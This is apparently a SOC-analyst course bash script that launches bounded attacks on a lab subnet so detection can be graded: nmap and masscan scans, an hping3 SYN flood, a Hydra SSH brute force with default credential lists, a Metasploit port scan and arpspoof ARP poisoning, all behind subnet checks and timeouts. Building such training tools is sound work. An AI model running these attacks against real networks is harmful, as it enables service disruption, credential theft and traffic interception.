#!/usr/bin/env bash
#
# ============================================================================
#  Checker - SOC response-readiness attack launcher
# ============================================================================
#  Course : Cyberium Academy - NX220 (SOC Analyst)
# ============================================================================
#
#  PURPOSE
#  A SOC manager runs controlled attacks against the course lab network.
#  Each attack is logged. The SOC team's detection and response is then graded.
#
#  AUTHORISED LAB USE ONLY.
#  This script must only ever be pointed at the course lab network.
#  Set LAB_SUBNET below. The script refuses any target outside it.
#
#  Run it with sudo. Logging to /var/log and the raw-socket tools need root.
#      sudo ./Checker
#
# ============================================================================

# Fail on unset variables. Keep errors in pipelines visible.
# We do NOT use "set -e": the attack tools often return non-zero on purpose,
# and we check their exit codes by hand instead.
set -u -o pipefail

# ----------------------------------------------------------------------------
#  Configuration
# ----------------------------------------------------------------------------

# The default lab subnet. The operator can override it at startup.
# Press Enter at the prompt to accept this value. CIDR form.
readonly DEFAULT_LAB_SUBNET="192.168.56.0/24"

# The lab subnet actually in use. set_lab_subnet() fills it at run time.
# It is the ONLY network this script is allowed to attack.
LAB_SUBNET=""

# The log file. It lives under /var/log, so the script needs root.
readonly LOGFILE="/var/log/checker.log"

# Every attack stops after this many seconds. Nothing hangs forever.
readonly ATTACK_TIMEOUT=20

# Metasploit is the slow one: the framework loads before any scan starts, which
# alone can take 15-20s. It gets a longer ceiling so it is not killed mid-boot.
# The spinner returns as soon as the scan finishes, so this is a cap, not a wait.
readonly MSF_TIMEOUT=90

# Colours for the menu. This is one of the creativity improvements (see below).
readonly C_RED=$'\e[31m'
readonly C_GREEN=$'\e[32m'
readonly C_YELLOW=$'\e[33m'
readonly C_BLUE=$'\e[34m'
readonly C_BOLD=$'\e[1m'
readonly C_OFF=$'\e[0m'

# Filled in at run time by discover_hosts().
declare -a LIVE_HOSTS=()

# Every attack run this session, newest last. Shown in the results menu.
declare -a SESSION_RESULTS=()

# Full title and body of each run, parallel to SESSION_RESULTS, for re-viewing.
declare -a SESSION_TITLE=()
declare -a SESSION_BODY=()

# Holds the captured output of the most recent attack tool.
CAP_OUT=""

# Title and body of the most recent attack's result. run_attack prints them.
RESULT_TITLE=""
RESULT_TEXT=""

# choose_attack and choose_target set these instead of printing their pick on
# stdout. That lets them run WITHOUT a $(...) wrapper, so a rejected choice can
# call die() and stop the whole program. Inside $(...), die's exit only ends the
# sub-shell and the script would wrongly carry on.
PICK_INDEX=""
PICK_TARGET=""

# ----------------------------------------------------------------------------
#  Attack registry
#  Three parallel arrays: menu name, one-line description, function to call.
#  Add a new attack by adding one line to each array.
# ----------------------------------------------------------------------------
readonly -a ATTACK_NAMES=(
    "Nmap service scan"
    "Hping3 SYN flood"
    "Hydra SSH credential attack"
    "Masscan port sweep"
    "Metasploit TCP port scan"
    "Arpspoof gateway poison"
)
readonly -a ATTACK_DESCS=(
    "Nmap: find open ports and service versions on one host."
    "Hping3: send a bounded SYN flood to port 80 to test flood detection."
    "Hydra: try a tiny SSH user/password list to test brute-force alerts."
    "Masscan: sweep the top ports on one host, fast."
    "Metasploit: run the auxiliary TCP port scanner against one host."
    "Arpspoof: poison the host's ARP cache for the gateway, briefly."
)
readonly -a ATTACK_FUNCS=(
    "attack_nmap"
    "attack_hping3"
    "attack_hydra"
    "attack_masscan"
    "attack_msfconsole"
    "attack_arpspoof"
)

# ----------------------------------------------------------------------------
#  Helpers
# ----------------------------------------------------------------------------

# Print an error in red and stop the program.
die() {
    printf '%s[ERROR]%s %s\n' "$C_RED" "$C_OFF" "$1" >&2
    exit 1
}

# Print a yellow warning. Do not stop.
warn() {
    printf '%s[WARN]%s %s\n' "$C_YELLOW" "$C_OFF" "$1" >&2
}

# Print a green status line.
info() {
    printf '%s[*]%s %s\n' "$C_GREEN" "$C_OFF" "$1"
}

# Print the CHECKER banner. Blue and bold. Sits at the top of the screen.
show_banner() {
    printf '%s%s' "$C_BLUE" "$C_BOLD"
    cat <<'ART'
 ▗▄▄▖▗▖ ▗▖▗▄▄▄▖ ▗▄▄▖▗▖ ▗▖▗▄▄▄▖▗▄▄▖
▐▌   ▐▌ ▐▌▐▌   ▐▌   ▐▌▗▞▘▐▌   ▐▌ ▐▌
▐▌   ▐▛▀▜▌▐▛▀▀▘▐▌   ▐▛▚▖ ▐▛▀▀▘▐▛▀▚▖
▝▚▄▄▖▐▌ ▐▌▐▙▄▄▖▝▚▄▄▖▐▌ ▐▌▐▙▄▄▖▐▌ ▐▌
ART
    printf '%s\n' "$C_OFF"
}

# Print the live-host list, capped at 10 so a big network does not flood the
# screen. Shown once on the discovery screen. The full list stays reachable in
# the target menu, which is paged and searchable.
show_hosts() {
    local total=${#LIVE_HOSTS[@]}
    info "Found ${total} live host(s):"
    local h i=0
    for h in "${LIVE_HOSTS[@]}"; do
        (( i++ < 10 )) || break
        printf '    %s%s%s\n' "$C_BLUE" "$h" "$C_OFF"
    done
    if (( total > 10 )); then
        printf '    %s... and %d more. Choose an attack to target any host.%s\n' \
            "$C_YELLOW" "$((total - 10))" "$C_OFF"
    fi
}

# Clear the screen but keep the banner. The host list is NOT repeated here:
# it is shown once on the discovery screen, and the target menu is itself the
# host list. Used before each menu and before each attack result.
fresh_screen() {
    clear
    show_banner
}

# Print a titled result block. Every attack shows its results in this shape.
result_block() {
    printf '\n%s%s=== %s ===%s\n' "$C_BOLD" "$C_GREEN" "$1" "$C_OFF"
}

# Run a command while a spinner turns, so the screen never looks frozen.
# $1 is a label. The rest is the command. Its output is stored in CAP_OUT.
# The spinner line is yellow, so it stands out from the green status lines.
run_spinner() {
    local label="$1"; shift
    local tmp pid rc frames='|/-\' i=0
    tmp="$(mktemp)"
    # Start the command in the background. Send its output to a temp file.
    ( "$@" >"$tmp" 2>&1 ) &
    pid=$!
    # Hide the cursor so no block sits after the spinner. Restore it on return,
    # even if the attack is interrupted.
    printf '\e[?25l'
    trap 'printf "\e[?25h"' RETURN
    # Turn the spinner on the same line until the command exits.
    while kill -0 "$pid" 2>/dev/null; do
        printf '\r   %s[%s]%s %s ' "$C_YELLOW" "${frames:i++%4:1}" "$C_OFF" "$label"
        sleep 0.1
    done
    wait "$pid"; rc=$?
    # Clear the spinner line, leave one tidy "done" line, show the cursor again.
    printf '\r   %s[+]%s %s ... done\e[K\n' "$C_GREEN" "$C_OFF" "$label"
    printf '\e[?25h'
    CAP_OUT="$(cat "$tmp")"
    rm -f "$tmp"
    return "$rc"
}

# Check the script runs as root. Logging and raw sockets need it.
require_root() {
    if [[ "${EUID}" -ne 0 ]]; then
        die "Run this script with sudo. Example: sudo ./Checker"
    fi
}

# Check an IP string is four numbers 0-255. This is a creativity improvement:
# it blocks typos and host names before any tool runs.
is_valid_ip() {
    local ip="$1"
    local octet
    [[ "$ip" =~ ^([0-9]{1,3})\.([0-9]{1,3})\.([0-9]{1,3})\.([0-9]{1,3})$ ]] || return 1
    for octet in "${BASH_REMATCH[@]:1}"; do
        (( octet <= 255 )) || return 1
    done
    return 0
}

# Check a string is CIDR form: a valid IPv4, a slash, a prefix 0-32.
is_valid_cidr() {
    local cidr="$1"
    [[ "$cidr" == */* ]] || return 1
    local ip="${cidr%/*}"
    local bits="${cidr#*/}"
    [[ "$bits" =~ ^[0-9]+$ ]] || return 1
    (( bits >= 0 && bits <= 32 )) || return 1
    is_valid_ip "$ip" || return 1
    return 0
}

# Ask the operator which lab subnet to use. Enter keeps the default.
# This runs before any attack, so the safety gate uses the chosen subnet.
set_lab_subnet() {
    local reply
    read -r -p "Lab subnet in CIDR form [${DEFAULT_LAB_SUBNET}]: " reply
    reply="${reply:-$DEFAULT_LAB_SUBNET}"
    is_valid_cidr "$reply" || die "'$reply' is not a valid CIDR subnet. Exit."
    LAB_SUBNET="$reply"
    info "Lab subnet set to ${LAB_SUBNET}."
}

# Check an IP sits inside LAB_SUBNET. This is the core safety gate.
# It turns the written "lab only" rule into an enforced check.
ip_in_lab() {
    local ip="$1"
    local net="${LAB_SUBNET%/*}"
    local bits="${LAB_SUBNET#*/}"
    local ip_num net_num mask

    # Turn a dotted IP into a single 32-bit number.
    ip_to_num() {
        local a b c d
        IFS=. read -r a b c d <<<"$1"
        echo $(( (a << 24) + (b << 16) + (c << 8) + d ))
    }

    ip_num=$(ip_to_num "$ip")
    net_num=$(ip_to_num "$net")
    mask=$(( 0xFFFFFFFF << (32 - bits) & 0xFFFFFFFF ))
    [[ $(( ip_num & mask )) -eq $(( net_num & mask )) ]]
}

# Warn if a required tool is missing. Return 1 so the caller can skip it.
need_tool() {
    if ! command -v "$1" >/dev/null 2>&1; then
        warn "Tool '$1' is not installed. This attack will not run."
        return 1
    fi
    return 0
}

# Append one structured line to the log. This is a creativity improvement:
# fixed fields (pipe-separated) make the log easy to parse in the SOC SIEM.
# Fields: timestamp | operator | attack name | target
log_attack() {
    local attack_name="$1"
    local target="$2"
    local stamp operator
    stamp="$(date '+%Y-%m-%dT%H:%M:%S%z')"
    operator="${SUDO_USER:-${USER:-unknown}}"
    printf '%s | %s | %s | %s\n' \
        "$stamp" "$operator" "$attack_name" "$target" >>"$LOGFILE" \
        || warn "Could not write to $LOGFILE."
}

# ----------------------------------------------------------------------------
#  Safety gate
#  Show the warning. Make the operator confirm before anything runs.
# ----------------------------------------------------------------------------
confirm_lab() {
    printf '\n%s%s' "$C_RED" "$C_BOLD"
    cat <<'BANNER'
  ====================================================================
   WARNING - AUTHORISED LAB USE ONLY
   This tool launches real attacks. Point it ONLY at the course lab.
   Attacking any other network is illegal and against course rules.
  ====================================================================
BANNER
    printf '%s' "$C_OFF"
    info "Allowed target network: ${LAB_SUBNET}"
    local reply
    read -r -p "Type YES to confirm you are on the lab network: " reply
    if [[ "$reply" != "YES" ]]; then
        die "Not confirmed. Exit."
    fi
}

# ----------------------------------------------------------------------------
#  Host discovery
#  Sweep the lab subnet. Store every live host in LIVE_HOSTS.
# ----------------------------------------------------------------------------
discover_hosts() {
    need_tool nmap || die "nmap is needed to discover hosts."
    info "Sweeping ${LAB_SUBNET} for live hosts. Please wait."

    # -sn = ping sweep, no port scan. grep the reported addresses.
    local line
    while IFS= read -r line; do
        LIVE_HOSTS+=("$line")
    done < <(nmap -sn "$LAB_SUBNET" -oG - 2>/dev/null \
             | awk '/Status: Up/{print $2}')

    if [[ "${#LIVE_HOSTS[@]}" -eq 0 ]]; then
        die "No live hosts found in ${LAB_SUBNET}. Check the lab is up."
    fi

    # Clear the sweep chatter. Show the banner and the hosts we found, once.
    # The attack menu that follows does not repeat this list.
    clear
    show_banner
    show_hosts
    printf '\n'
    read -r -p "Press Enter to continue to the attacks. " _
}

# ----------------------------------------------------------------------------
#  Target selection
#  Show the found hosts as a numbered menu, 10 per page. The operator pages
#  with n/p, searches with s, picks a number, types any lab IP, or picks one
#  at random. Every target is checked for format and for being inside the lab
#  subnet. This menu is the host list, so the top host list is not repeated.
#  Paging and search are creativity improvements: they keep a 200-host network
#  usable without flooding the screen.
# ----------------------------------------------------------------------------
choose_target() {
    # "view" is the list currently shown: all live hosts, or a search result.
    local -a view=("${LIVE_HOSTS[@]}")
    local page=0 per=10 target pick

    while true; do
        local total=${#view[@]}
        local pages=$(( (total + per - 1) / per ))
        (( pages < 1 )) && pages=1
        (( page >= pages )) && page=$(( pages - 1 ))
        (( page < 0 )) && page=0
        local start=$(( page * per ))

        # Clear and redraw on stderr, so the chosen IP is the only thing on stdout.
        {
            clear
            show_banner
            printf '\n%s%sChoose a target  (page %d/%d, %d host(s))%s\n' \
                "$C_BOLD" "$C_BLUE" "$((page + 1))" "$pages" "$total" "$C_OFF"
            local i
            for (( i = start; i < start + per && i < total; i++ )); do
                printf '  %s%d%s) %s\n' \
                    "$C_GREEN" "$((i + 1))" "$C_OFF" "${view[$i]}"
            done
            (( pages > 1 && page < pages - 1 )) && \
                printf '  %sn%s) Next page\n' "$C_GREEN" "$C_OFF"
            (( pages > 1 && page > 0 )) && \
                printf '  %sp%s) Previous page\n' "$C_GREEN" "$C_OFF"
            printf '  %ss%s) Search hosts by text\n' "$C_GREEN" "$C_OFF"
            printf '  %sr%s) Pick one at random\n' "$C_GREEN" "$C_OFF"
            printf '  %sb%s) Go back to the attack menu\n' "$C_GREEN" "$C_OFF"
            printf '     Or type any IP inside %s\n' "$LAB_SUBNET"
        } >&2

        read -r -p "Target number, n/p page, s search, r random, b back, or an IP: " pick >&2

        case "$pick" in
            b|B)
                # Operator changed their mind. Return 11 = go back to attacks.
                return 11
                ;;
            n|N)
                (( page < pages - 1 )) && page=$(( page + 1 ))
                continue
                ;;
            p|P)
                (( page > 0 )) && page=$(( page - 1 ))
                continue
                ;;
            s|S)
                # Filter the live hosts by a typed substring. Blank clears it.
                local term
                read -r -p "Search host text (blank to show all): " term >&2
                if [[ -z "$term" ]]; then
                    view=("${LIVE_HOSTS[@]}")
                else
                    local -a hits=()
                    local h
                    for h in "${LIVE_HOSTS[@]}"; do
                        [[ "$h" == *"$term"* ]] && hits+=("$h")
                    done
                    if [[ "${#hits[@]}" -eq 0 ]]; then
                        warn "No host matches '$term'."
                        read -r -p "Press Enter. " _ >&2
                    else
                        view=("${hits[@]}")
                    fi
                fi
                page=0
                continue
                ;;
            r|R)
                # Random pick from all discovered hosts, not just this page.
                target="${LIVE_HOSTS[ RANDOM % ${#LIVE_HOSTS[@]} ]}"
                info "Random target: $target" >&2
                ;;
            *)
                if [[ "$pick" =~ ^[0-9]+$ ]] && (( pick >= 1 && pick <= total )); then
                    # A menu number: take that host from the current view.
                    target="${view[ pick - 1 ]}"
                else
                    # Anything else is treated as a typed IP address.
                    target="$pick"
                fi
                ;;
        esac

        is_valid_ip "$target" || die "'$target' is not a valid IPv4 address."
        ip_in_lab "$target"   || die "'$target' is outside the lab ${LAB_SUBNET}. Refused."

        PICK_TARGET="$target"
        return 0
    done
}

# ----------------------------------------------------------------------------
#  Attack functions
#  Each one prints its own description, then runs under a timeout.
#  Each one only touches the single target it is given.
# ----------------------------------------------------------------------------

attack_nmap() {
    local target="$1"
    info "${ATTACK_DESCS[0]}"
    need_tool nmap || return 1
    # -sV service versions, top 100 ports, moderate speed. Spinner while it runs.
    run_spinner "Scanning ${target}" timeout "$ATTACK_TIMEOUT" nmap -sV --top-ports 100 -T4 "$target"
    local rc=$?
    # Keep only the open-port rows, e.g. "22/tcp open ssh OpenSSH 10.6".
    RESULT_TITLE="Open ports on ${target}"
    local rows
    rows="$(printf '%s\n' "$CAP_OUT" | awk '/^[0-9]+\/(tcp|udp)/ && /open/{print "  "$0}')"
    if [[ -n "$rows" ]]; then
        RESULT_TEXT="$rows"
    else
        RESULT_TEXT="  No open ports found in the top 100."
    fi
    (( rc == 0 || rc == 124 )) || warn "nmap exit code $rc."
}

attack_hping3() {
    local target="$1"
    info "${ATTACK_DESCS[1]}"
    need_tool hping3 || return 1
    # Bounded SYN flood. 'timeout -s INT' makes hping3 print its stats on stop.
    # The bound is what makes this safe to grade, not a real outage.
    run_spinner "Flooding ${target}:80" timeout -s INT "$ATTACK_TIMEOUT" hping3 -S -p 80 --flood "$target"
    local rc=$?
    RESULT_TITLE="SYN flood result for ${target}"
    # Flood mode keeps no packet count. State plainly what ran, add any stats.
    RESULT_TEXT="  Sent a SYN flood to ${target} port 80 for ${ATTACK_TIMEOUT}s."
    local stat
    stat="$(printf '%s\n' "$CAP_OUT" | grep -E 'packets|packet loss' | sed 's/^/  /')"
    if [[ -n "$stat" ]]; then
        RESULT_TEXT="${RESULT_TEXT}"$'\n'"${stat}"
    fi
    (( rc == 0 || rc == 124 )) || warn "hping3 exit code $rc."
}

attack_hydra() {
    local target="$1"
    info "${ATTACK_DESCS[2]}"
    need_tool hydra || return 1
    # Tiny built-in lists. The goal is to trigger a SOC brute-force alert,
    # not to actually break in. Lists live in a temp dir and are removed.
    local tmp users pass
    tmp="$(mktemp -d)"
    users="$tmp/users.txt"
    pass="$tmp/pass.txt"
    # Known-good lab logins first, so a slow target is cracked fast.
    printf 'msfadmin\nuser\nservice\nroot\nadmin\n'                 >"$users"
    printf 'msfadmin\nuser\nservice\nroot\npassword\n123456\nadmin\ntoor\n' >"$pass"
    run_spinner "Brute forcing SSH on ${target}" timeout "$ATTACK_TIMEOUT" hydra -L "$users" -P "$pass" -t 4 "ssh://$target"
    local rc=$?
    rm -rf "$tmp"
    RESULT_TITLE="SSH login result on ${target}"
    # A found login looks like: [22][ssh] host: X login: Y password: Z
    local found err
    found="$(printf '%s\n' "$CAP_OUT" | grep -E '\[[0-9]+\]\[ssh\]' | sed 's/^/  /')"
    if [[ -n "$found" ]]; then
        RESULT_TEXT="${C_RED}${found}${C_OFF}"
    else
        # No login found. Say why: a true miss, or a failed connection.
        err="$(printf '%s\n' "$CAP_OUT" | grep -E 'could not connect|kex error|\[ERROR\]' | head -1)"
        if [[ -n "$err" ]]; then
            RESULT_TEXT="$(printf '  Could not attack SSH on %s. Connection failed:\n  %s' "$target" "$err")"
        else
            RESULT_TEXT="  No valid credentials found."
        fi
    fi
    (( rc == 0 || rc == 124 )) || warn "hydra exit code $rc."
}

attack_masscan() {
    local target="$1"
    info "${ATTACK_DESCS[3]}"
    need_tool masscan || return 1
    # Sweep the chosen host's top ports at a capped rate.
    # Rate cap and timeout keep the lab switch healthy.
    run_spinner "Sweeping 1-1024 on ${target}" timeout "$ATTACK_TIMEOUT" masscan "$target" -p1-1024 --rate 1000
    local rc=$?
    RESULT_TITLE="Open ports on ${target} (masscan)"
    # masscan prints: "Discovered open port 22/tcp on 192.168.1.220"
    local disc
    disc="$(printf '%s\n' "$CAP_OUT" | grep -E 'Discovered open port' | sed 's/^/  /')"
    if [[ -n "$disc" ]]; then
        RESULT_TEXT="$disc"
    else
        RESULT_TEXT="  No open ports found in 1-1024."
    fi
    (( rc == 0 || rc == 124 )) || warn "masscan exit code $rc."
}

attack_msfconsole() {
    local target="$1"
    info "${ATTACK_DESCS[4]}"
    need_tool msfconsole || return 1
    # Run one auxiliary scanner non-interactively, then quit. It is slow to start,
    # so it uses MSF_TIMEOUT (longer) and THREADS to scan the ports in parallel.
    run_spinner "Metasploit scan on ${target}" timeout "$MSF_TIMEOUT" msfconsole -q -x \
        "use auxiliary/scanner/portscan/tcp; set RHOSTS $target; set PORTS 1-1024; set THREADS 50; run; exit"
    local rc=$?
    RESULT_TITLE="Open ports on ${target} (metasploit)"
    # Open ports print as: "192.168.1.220:22 - TCP OPEN"
    local open
    open="$(printf '%s\n' "$CAP_OUT" | grep -E 'TCP OPEN' | sed 's/^/  /')"
    if [[ -n "$open" ]]; then
        RESULT_TEXT="$open"
    else
        RESULT_TEXT="  No open ports found in 1-1024."
    fi
    (( rc == 0 || rc == 124 )) || warn "msfconsole exit code $rc."
}

attack_arpspoof() {
    local target="$1"
    info "${ATTACK_DESCS[5]}"
    need_tool arpspoof || return 1
    # Find the interface and source IP that actually reach the target.
    # This makes the spoof follow the target's network, lab or Docker bridge.
    local gw iface src
    iface="$(ip route get "$target" 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="dev"){print $(i+1); exit}}')"
    src="$(ip route get "$target" 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="src"){print $(i+1); exit}}')"
    if [[ -z "$iface" ]]; then
        warn "No route to ${target}. Skip arpspoof."
        RESULT_TITLE="ARP poison skipped"
        RESULT_TEXT="  No route to ${target} from this machine."
        return 1
    fi
    # The gateway we impersonate: the default gateway on that interface, or the
    # interface's own address when it has no default route (e.g. a Docker bridge).
    gw="$(ip route show default dev "$iface" 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="via"){print $(i+1); exit}}')"
    if [[ -z "$gw" ]]; then
        gw="$src"
    fi
    if [[ -z "$gw" ]]; then
        warn "No gateway for ${target} on ${iface}. Skip arpspoof."
        RESULT_TITLE="ARP poison skipped"
        RESULT_TEXT="  Could not find a gateway on interface ${iface}."
        return 1
    fi
    # The target must differ from the gateway. Poisoning the gateway about
    # itself does nothing: an ARP spoof needs a separate victim.
    if [[ "$target" == "$gw" ]]; then
        warn "Target ${target} is the gateway. Pick a different host. Skip."
        RESULT_TITLE="ARP poison skipped"
        RESULT_TEXT="  Target ${target} is the gateway. ARP spoof needs a separate victim."
        return 1
    fi
    # Bounded poison: timeout stops it after a few seconds.
    run_spinner "Poisoning ${target} via ${iface}" timeout "$ATTACK_TIMEOUT" arpspoof -i "$iface" -t "$target" "$gw"
    local rc=$?
    RESULT_TITLE="ARP poison summary"
    # Count how many spoofed ARP replies went out.
    local count
    count="$(printf '%s\n' "$CAP_OUT" | grep -c 'arp reply')"
    RESULT_TEXT="$(printf '  Target          : %s\n  Gateway spoofed : %s\n  Interface       : %s\n  ARP replies sent: %s' \
        "$target" "$gw" "$iface" "$count")"
    (( rc == 0 || rc == 124 )) || warn "arpspoof exit code $rc."
}

# ----------------------------------------------------------------------------
#  Attack menu
#  Show every attack with its description. Let the operator pick one,
#  or pick one at random. Invalid input stops the program.
# ----------------------------------------------------------------------------
choose_attack() {
    local i
    {
        printf '\n%s%sAvailable attacks%s\n' "$C_BOLD" "$C_BLUE" "$C_OFF"
        for i in "${!ATTACK_NAMES[@]}"; do
            printf '  %s%d%s) %s%s%s\n' \
                "$C_GREEN" "$((i + 1))" "$C_OFF" \
                "$C_BOLD" "${ATTACK_NAMES[$i]}" "$C_OFF"
            printf '       %s\n' "${ATTACK_DESCS[$i]}"
        done
        printf '  %sr%s) Pick one at random\n' "$C_GREEN" "$C_OFF"
        printf '  %sq%s) Quit\n' "$C_GREEN" "$C_OFF"
    } >&2

    local pick
    read -r -p "Choose an attack number, r for random, or q to quit: " pick >&2

    local index
    if [[ "$pick" == "q" || "$pick" == "Q" || "$pick" == "quit" || "$pick" == "exit" ]]; then
        # Clean quit from the attack menu. Return 10 = quit; run_attack exits.
        return 10
    elif [[ "$pick" == "r" || "$pick" == "R" ]]; then
        index=$(( RANDOM % ${#ATTACK_NAMES[@]} ))
        info "Random attack: ${ATTACK_NAMES[$index]}" >&2
    elif [[ "$pick" =~ ^[0-9]+$ ]] && (( pick >= 1 && pick <= ${#ATTACK_NAMES[@]} )); then
        index=$(( pick - 1 ))
    else
        # Requirement: invalid input prints a clear error and exits.
        die "'$pick' is not a valid choice. Exit."
    fi

    PICK_INDEX="$index"
    return 0
}

# ----------------------------------------------------------------------------
#  Session results menu
#  Show every attack run so far this session, newest last.
# ----------------------------------------------------------------------------
show_results() {
    printf '\n%s%sResults this session%s\n' "$C_BOLD" "$C_BLUE" "$C_OFF"
    if [[ "${#SESSION_RESULTS[@]}" -eq 0 ]]; then
        printf '  (none yet)\n'
        return
    fi
    local n=1 r
    for r in "${SESSION_RESULTS[@]}"; do
        printf '  %s%d%s) %s\n' "$C_GREEN" "$n" "$C_OFF" "$r"
        n=$((n + 1))
    done
}

# ----------------------------------------------------------------------------
#  Session menu
#  Show the results. Let the operator view any past result by number,
#  start a new attack, or quit. Returns 0 for a new attack, 1 to quit.
# ----------------------------------------------------------------------------
session_menu() {
    local choice
    while true; do
        show_results
        read -r -p "View a result by number, n for a new attack, q to quit: " choice
        if [[ "$choice" == "n" || "$choice" == "N" ]]; then
            return 0
        elif [[ "$choice" == "q" || "$choice" == "Q" || "$choice" == "quit" || "$choice" == "exit" ]]; then
            return 1
        elif [[ "$choice" =~ ^[0-9]+$ ]] && (( choice >= 1 && choice <= ${#SESSION_TITLE[@]} )); then
            # Re-show that stored result on a clean screen.
            fresh_screen
            result_block "${SESSION_TITLE[choice - 1]}"
            printf '%s\n' "${SESSION_BODY[choice - 1]}"
        else
            warn "Not a choice. Type a number, n, or q."
        fi
    done
}

# ----------------------------------------------------------------------------
#  Run one attack
#  Pick an attack, pick a target, log it, launch it, record the result.
# ----------------------------------------------------------------------------
run_attack() {
    local index target func
    # Pick an attack, then a target. Both functions are called directly (NOT in
    # $(...)), so an invalid choice can die() and stop the whole program. They
    # report their pick in PICK_INDEX / PICK_TARGET and by return code:
    #   choose_attack:  0 = picked,  10 = quit
    #   choose_target:  0 = picked,  11 = go back to the attack menu
    while true; do
        fresh_screen
        if ! choose_attack; then
            # Non-zero here means quit. Tell main to stop the loop.
            return 1
        fi
        index="$PICK_INDEX"
        choose_target
        if [[ $? -eq 11 ]]; then
            continue
        fi
        target="$PICK_TARGET"
        break
    done
    func="${ATTACK_FUNCS[$index]}"

    # Clean screen. Keep banner and hosts. Run the attack with live progress.
    fresh_screen
    info "Launching: ${ATTACK_NAMES[$index]}  ->  $target"
    log_attack "${ATTACK_NAMES[$index]}" "$target"

    # Defaults, in case the tool is missing or returns nothing.
    RESULT_TITLE="${ATTACK_NAMES[$index]}"
    RESULT_TEXT="  Attack did not run (tool missing or no reply)."

    # Call the chosen attack function by name. It fills RESULT_TITLE and RESULT_TEXT.
    "$func" "$target"

    # Remember it for the results menu, with the full result for re-viewing.
    local stamp
    stamp="$(date '+%H:%M:%S')"
    SESSION_RESULTS+=("$stamp  ${ATTACK_NAMES[$index]}  ->  $target")
    SESSION_TITLE+=("$RESULT_TITLE")
    SESSION_BODY+=("$RESULT_TEXT")

    # Clean again. Show only this attack's result.
    fresh_screen
    result_block "$RESULT_TITLE"
    printf '%s\n' "$RESULT_TEXT"
    info "Logged to $LOGFILE."
}

# ----------------------------------------------------------------------------
#  Main flow
#  Set up once, then loop: run an attack, show results, offer another.
# ----------------------------------------------------------------------------
main() {
    fresh_screen
    require_root
    set_lab_subnet
    confirm_lab
    discover_hosts

    while true; do
        # run_attack returns non-zero when the operator quits at the attack menu.
        if ! run_attack; then
            info "Exit. All attacks logged to $LOGFILE."
            break
        fi
        # Let the operator view results or choose what to do next.
        if session_menu; then
            # New attack: wipe the screen but keep the banner and hosts.
            fresh_screen
        else
            info "Exit. All attacks logged to $LOGFILE."
            break
        fi
    done
}

main "$@"
